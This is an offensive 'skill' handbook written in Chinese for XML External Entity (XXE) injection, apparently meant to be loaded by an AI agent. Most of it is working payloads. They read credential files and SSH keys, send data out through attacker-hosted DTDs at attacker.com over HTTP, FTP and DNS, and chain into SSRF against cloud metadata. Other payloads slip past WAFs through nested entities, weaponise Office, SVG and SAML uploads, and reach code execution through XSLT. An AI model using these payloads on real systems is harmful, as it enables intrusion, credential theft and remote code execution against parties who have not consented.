---
name: xxe-xml-external-entity
description: >-
  XXE 手册。当 XML、SVG、OOXML、SOAP 或解析器驱动的导入流程可能解析外部实体、文件或内网资源时使用。
---

# SKILL：XML 外部实体注入（XXE）— 专家攻击手册

> **AI 加载指令**：专家级 XXE 技术。涵盖所有注入上下文（SOAP、REST JSON→XML 解析器、Office 文件、SVG）、OOB 外带（直接读取失败时至关重要）、盲 XXE 检测，以及 XXE 转 SSRF 链。基础模型常常遗漏 OOB 和非 XML 上下文中的 XXE。对于真实世界 CVE 链、Office docx XXE 分步操作、PHP expect:// RCE 以及 Solr XXE+RCE，请加载配套文档 [SCENARIOS.md](./SCENARIOS.md)。

## 0. 相关路由

同时加载：

- 当 XXE 可通过 SVG、OOXML、导入或预览管道触达时，加载 [upload insecure files](../upload-insecure-files/SKILL.md)

### 扩展场景

需要以下内容时也请加载 [SCENARIOS.md](./SCENARIOS.md)：
- Apache Solr XXE + RCE 链（CVE-2017-12629）— 用 XXE 读取配置，再用 VelocityResponseWriter 实现 RCE
- Office docx XXE 分步操作 — 解压 → 向 `word/document.xml` 或 `[Content_Types].xml` 注入 DOCTYPE → 重新打包 → 上传
- 基于 DOCTYPE 的盲 SSRF — `PUBLIC` 外部 DTD 引用可在无实体回显时触发 HTTP 回调
- 通过 XXE 使用 PHP `expect://` 协议 — 安装 expect 扩展时直接执行命令
- 通过错误消息实施盲 XXE — 强制触发文件路径错误，在异常文本中泄露内容
- SOAP Web 服务中的 XXE — 向 SOAP Envelope/Body 元素注入实体

---

## 1. 经典 XXE PAYLOAD

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root><data>&xxe;</data></root>
```

如果 `/etc/passwd` 在响应中回显 → 确认文件读取。

---

## 2. 攻击面发现

### 直接 XML 输入
- SOAP 端点（`text/xml`、`application/soap+xml`）
- 接受 `application/xml` 的 REST API
- 文件上传：`.xlsx`、`.docx`、`.pptx`（Office Open XML）
- SVG 上传（SVG 即 XML）
- RSS/Atom feed 解析器
- 支持 XML 配置导入的 Web 服务

### 不明显的 XML 处理
将**任意** JSON POST 的 `Content-Type` 请求头改为：
```
Content-Type: application/xml
```
然后把请求体改写为 XML — 许多后端使用双格式解析器或自动检测。

### PDF 生成器
某些 HTML→PDF 工具（wkhtmltopdf、PrinceXML）会通过内嵌 URL 执行 SSRF，但也会解析内嵌在 HTML 中的 SVG/XML 里的外部实体。

---

## 3. OOB（带外）XXE — 关键

当直接实体回显失败时使用（服务器解析但不回显实体内容）：

### 步骤 1：盲检测
```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://BURP_COLLABORATOR/">]>
<root>&xxe;</root>
```
collaborator 收到 DNS/HTTP 命中 → 确认 XXE（即使未返回文件内容）。

### 步骤 2：通过攻击者托管的 DTD 进行 OOB 文件外带
**攻击者服务器在 `http://attacker.com/evil.dtd` 托管恶意 DTD**：
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % exfil "<!ENTITY exfiltrate SYSTEM 'http://attacker.com/?data=%file;'>">
%exfil;
```

**发送给目标的 payload**：
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd">
  %dtd;
]>
<root>&exfiltrate;</root>
```
文件内容会出现在攻击者的 HTTP 服务器请求日志中。

### 步骤 3：基于报错的 OOB（HTTP 被阻断时的替代方案）
利用故意触发的错误在错误消息中泄露数据：
```xml
<!-- attacker.com/error.dtd -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY % error SYSTEM 'file:///NONEXISTENT/%file;'>">
%eval;
%error;
```

---

## 4. XXE 文件读取目标

**Linux**：
```
/etc/passwd
/etc/shadow  (requires root)
/etc/hosts
/proc/self/environ      ← environment variables (DB creds, API keys)
/proc/self/cmdline      ← process command line
/var/log/apache2/access.log  ← may contain passwords in URLs
/home/USER/.ssh/id_rsa  ← SSH private key
/home/USER/.aws/credentials ← AWS keys
/home/USER/.bash_history
```

**Windows**：
```
C:\Windows\System32\drivers\etc\hosts
C:\inetpub\wwwroot\web.config    ← ASP.NET connection strings
C:\xampp\htdocs\wp-config.php    ← WordPress DB credentials
C:\Users\Administrator\.ssh\id_rsa
```

---

## 5. SVG XXE（文件上传上下文）

当接受 SVG 上传并被提供访问/处理时：
```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="500" height="100">
  <text font-size="16">&xxe;</text>
</svg>
```
上传为 `.svg` → `GET /uploads/file.svg` → 响应中出现文件内容。

---

## 6. OFFICE 文件 XXE（docx/xlsx/pptx）

Office 文件是包含 XML 的 ZIP 归档。向 `[Content_Types].xml` 或 `word/document.xml` 注入：

```bash
# Step 1: extract
unzip original.docx -d extracted/

# Step 2: edit word/document.xml — add malicious DTD
# Add after <?xml version="1.0" encoding="UTF-8" standalone="yes"?>:
# <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
# Then use &xxe; inside document text

# Step 3: repackage
cd extracted && zip -r ../malicious.docx .
```

---

## 7. SOAP 端点 XXE

SOAP 请求按定义会解析 XML。向 SOAP envelope 注入外部实体：

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <getUser>
      <id>&xxe;</id>
    </getUser>
  </soap:Body>
</soap:Envelope>
```

---

## 8. XXE → SSRF 链

XXE 外部实体可以指向内网 HTTP 端点（与 SSRF 相同）：
```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
]>
<root>&xxe;</root>
```
这将 XXE 文件读取 + SSRF 合并进单个 payload。

---

## 9. XInclude 攻击

当服务端处理 XInclude（从其他来源导入 XML），但你无法控制 DOCTYPE 时：
```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include href="file:///etc/passwd" parse="text"/>
</foo>
```

适用于：Apache Cocoon、Xerces-J、启用了 XInclude 支持的 libxml2。

---

## 10. XXE 中的协议处理器

```xml
<!-- HTTP (SSRF) -->
<!ENTITY xxe SYSTEM "http://internal.company.com/admin/">

<!-- File read -->
<!ENTITY xxe SYSTEM "file:///etc/passwd">

<!-- PHP wrapper (if PHP with libxml2) -->
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!-- Decode base64 in response to get file contents -->

<!-- FTP (exfil / port scan) -->
<!ENTITY xxe SYSTEM "ftp://attacker.com:21/x">

<!-- Gopher (Redis, SMTP) -->
<!ENTITY xxe SYSTEM "gopher://127.0.0.1:6379/info%0d%0a">
```

---

## 11. 绕过防御

### 解析器阻止 DOCTYPE
尝试 XInclude（无需 DOCTYPE，见 §9）。

### 仅允许特定的 XML schema
如果存在 schema 校验：在 schema 校验之后、实体处理之前注入注释或 CDATA。

### 响应编码问题（响应中包含二进制）
使用 PHP filter 进行 base64 编码：
```xml
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
```

### OOB 的网络限制
通过 `SYSTEM "file://HASH.attacker.com"` 使用仅 DNS 的 OOB — 无需 HTTP，DNS 查询即可泄露数据。

---

## 12. 快速检测清单

```
□ Find XML input point (or JSON→XML transformation)
□ Send basic entity: <!ENTITY xxe "test"> → &xxe; in body → does "test" reflect?
□ If yes → file read: SYSTEM "file:///etc/passwd"
□ If no reflection → OOB test via Collaborator URL
□ If OOB hit → set up attacker DTD for file exfiltration
□ Try SVG upload with XXE
□ Try Content-Type: application/xml on JSON endpoints
□ Try XInclude if DOCTYPE-based fails
```

---

## 13. 本地 DTD 注入（盲 XXE 放大）

当外部实体被阻止但服务器上存在本地 DTD 文件时：

### 技术

```xml
<!-- Override an entity defined in a LOCAL DTD file -->
<!DOCTYPE foo [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
  <!ENTITY % ISOamso '
    <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
    &#x25;eval;
    &#x25;error;
  '>
  %local_dtd;
]>
```

### 常见本地 DTD 路径

#### Linux

```
/usr/share/yelp/dtd/docbookx.dtd           # GNOME Help
/usr/share/xml/fontconfig/fonts.dtd         # Fontconfig
/usr/share/sgml/docbook/xml-dtd-*/docbookx.dtd
/usr/share/xml/scrollkeeper/dtds/scrollkeeper-omf.dtd
/opt/IBM/WebSphere/AppServer/properties/sip-app_1_0.dtd
/usr/share/struts/struts-config_1_0.dtd     # Apache Struts
/usr/share/nmap/nmap.dtd                    # Nmap
/opt/zaproxy/xml/alert.dtd                  # OWASP ZAP
```

#### Windows

```
C:\Windows\System32\wbem\xml\cim20.dtd            # WMI
C:\Windows\System32\wbem\xml\wmi20.dtd             # WMI
C:\Program Files\IBM\WebSphere\*.dtd               # WebSphere
C:\Program Files (x86)\Lotus\*.dtd                 # Lotus Notes
```

#### JAR 文件内部（Java 应用）

```
jar:file:///usr/share/java/tomcat-*.jar!/javax/servlet/resources/web-app_2_3.dtd
jar:file:///opt/wildfly/modules/*.jar!/org/jboss/as/*.dtd
file:///usr/share/java/struts2-core-*.jar!/struts-2.5.dtd
```

### 为什么有效

- 外部连接被阻止（防火墙/WAF/出口过滤）
- 但指向本地文件的 file:// 通常被允许
- 本地 DTD 是受信任的 → 实体覆盖可注入攻击者控制的定义
- 错误消息或通过 file:// 的盲提取仍然有效

---

## 14. 其他 OOB 外带通道

### 基于 FTP 的外带（逐行）

FTP 协议逐行发送数据，因此在基于 HTTP 的 OOB 会在换行处截断时，适合多行文件外带：

```xml
<!-- attacker.com/ftp-exfil.dtd -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % exfil "<!ENTITY &#x25; send SYSTEM 'ftp://attacker.com:2121/%file;'>">
%exfil;
%send;
```

在 2121 端口运行恶意 FTP 服务器（例如 `xxeserv` 或自定义 Python）— 文件的每一行都会作为单独的 `RETR` 或 `CWD` 命令到达。

### HTTP 参数外带

```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % exfil "<!ENTITY &#x25; send SYSTEM 'http://attacker.com/?d=%file;'>">
%exfil;
%send;
```

Base64 编码避免了 HTTP URL 中换行/特殊字符的问题。在攻击者服务器上解码 `d=` 参数。

---

## 15. DTD 嵌套技巧 — 参数实体链

### 参数实体嵌套参数实体

用于绕过阻止在实体值中直接引用实体的解析器：

```xml
<!DOCTYPE foo [
  <!ENTITY % a "&#x25; b;">
  <!ENTITY % b SYSTEM "http://attacker.com/chain.dtd">
  %a;
]>
```

解析器会展开 `%a;` → `%b;` → 获取外部 DTD。某些 WAF 只检查第一层实体定义。

### 三层嵌套规避过滤

```xml
<!-- attacker.com/stage1.dtd -->
<!ENTITY % s2 SYSTEM "http://attacker.com/stage2.dtd">
%s2;

<!-- attacker.com/stage2.dtd -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % s3 "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?d=%file;'>">
%s3;
%exfil;
```

发送给目标的 payload 只引用 `stage1.dtd` — 实际的文件读取发生在两次 DTD 获取深处，从而规避浅层 WAF 检查。

---

## 16. 不常见格式中的 XXE

| 格式 | XML 位置 | 注入点 |
|--------|-------------|-----------------|
| **SOAP Envelope** | 整个请求体都是 XML | 在 `<soap:Envelope>` 前添加 DOCTYPE |
| **SVG 图片** | SVG 即 XML | 在 SVG 头部加入 `<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` |
| **OOXML (.docx)** | `word/document.xml`、`[Content_Types].xml` | 向任意 XML 成员注入 DOCTYPE + 实体 |
| **OOXML (.xlsx)** | `xl/sharedStrings.xml`、`xl/worksheets/sheet1.xml` | 在单元格值中放置实体引用 |
| **RSS/Atom feed** | feed 正文是 XML | 如果包含用户内容，则注入到 feed 条目中 |
| **SAML 断言** | SAML XML 令牌 | 在 `SAMLResponse` 参数（base64 解码后的 XML）中注入 DOCTYPE |
| **XMPP** | 协议消息是 XML stanza | 在消息体或 JID 字段中放置实体 |
| **GPX 文件** | GPS 轨迹数据为 XML | 通过接受 GPX 的文件上传端点 |
| **XHTML** | 严格 XHTML 是合法 XML | 在 XHTML 文档中注入 DOCTYPE |

### SAML XXE

```xml
<!-- Base64-decode the SAMLResponse, inject DOCTYPE -->
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol">
  <saml:Assertion>
    <saml:Subject>
      <saml:NameID>&xxe;</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>
```

重新编码为 base64，作为 `SAMLResponse` 参数提交。

---

## 17. 通过文件上传实施 XXE

### SVG 上传

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg" width="500" height="500">
  <text x="10" y="50" font-size="14">&xxe;</text>
</svg>
```

上传为头像/图片 → 查看上传的 SVG → 文件内容被渲染为文本。

### XLSX（Excel）上传

```bash
# 1. Create minimal .xlsx, unzip it
unzip report.xlsx -d xlsx_tmp/

# 2. Inject into xl/sharedStrings.xml
# Add after XML declaration:
# <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
# Replace a <t> element content with &xxe;

# 3. Repackage
cd xlsx_tmp && zip -r ../malicious.xlsx .
```

也可以注入到 `[Content_Types].xml`（大多数 OOXML 处理器会最先解析它）。

### DOCX 上传

```bash
# Target: word/document.xml
# Same approach: unzip → inject DOCTYPE + entity → repackage

# Alternative: inject into customXml/item1.xml if custom XML parts exist
```

### 处理管道攻击

即使上传的文件没有被直接渲染，服务端解析器（Apache POI、python-docx、OpenXML SDK）也可能在导入期间处理实体，触发 OOB 外带。

---

## 18. 基于报错的 XXE

强制 XML 解析器生成包含文件内容的错误消息：

### 方法 1：引用不存在的文件

```xml
<!-- attacker.com/error.dtd -->
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

解析器会尝试打开 `file:///nonexistent/<hostname_content>` → 错误消息中包含 hostname 的值。

### 方法 2：XML schema 校验错误

```xml
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; err SYSTEM 'jar:file:///nonexistent!/%file;'>">
  %eval;
  %err;
]>
```

`jar:` 协议处理器会生成包含展开后实体值的详细错误消息。

### 方法 3：整数溢出 / 类型错误

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % int "<!ENTITY &#x25; trick SYSTEM 'file:///%file;'>">
%int;
%trick;
```

解析器会尝试打开一个包含目标文件内容的文件路径 → 错误消息泄露内容。

---

## 19. XSLT 注入与 XXE 的关联

XSLT 处理器会解析 XML，可与 XXE 串联：

### XSLT 文件读取

```xml
<?xml version="1.0"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:value-of select="document('file:///etc/passwd')"/>
  </xsl:template>
</xsl:stylesheet>
```

### XSLT RCE（取决于处理器）

```xml
<!-- Xalan-J (Java) -->
<xsl:stylesheet version="1.0"
  xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:rt="http://xml.apache.org/xalan/java/java.lang.Runtime">
  <xsl:template match="/">
    <xsl:variable name="rtObj" select="rt:getRuntime()"/>
    <xsl:variable name="process" select="rt:exec($rtObj,'id')"/>
  </xsl:template>
</xsl:stylesheet>

<!-- PHP (libxslt with registerPHPFunctions) -->
<xsl:stylesheet version="1.0"
  xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:php="http://php.net/xsl">
  <xsl:template match="/">
    <xsl:value-of select="php:function('system','id')"/>
  </xsl:template>
</xsl:stylesheet>
```

### XXE → XSLT 链

如果目标接受带样式表引用（`<?xml-stylesheet?>`）的 XML 输入，同时注入外部实体和恶意 XSLT，可从文件读取升级到 RCE。
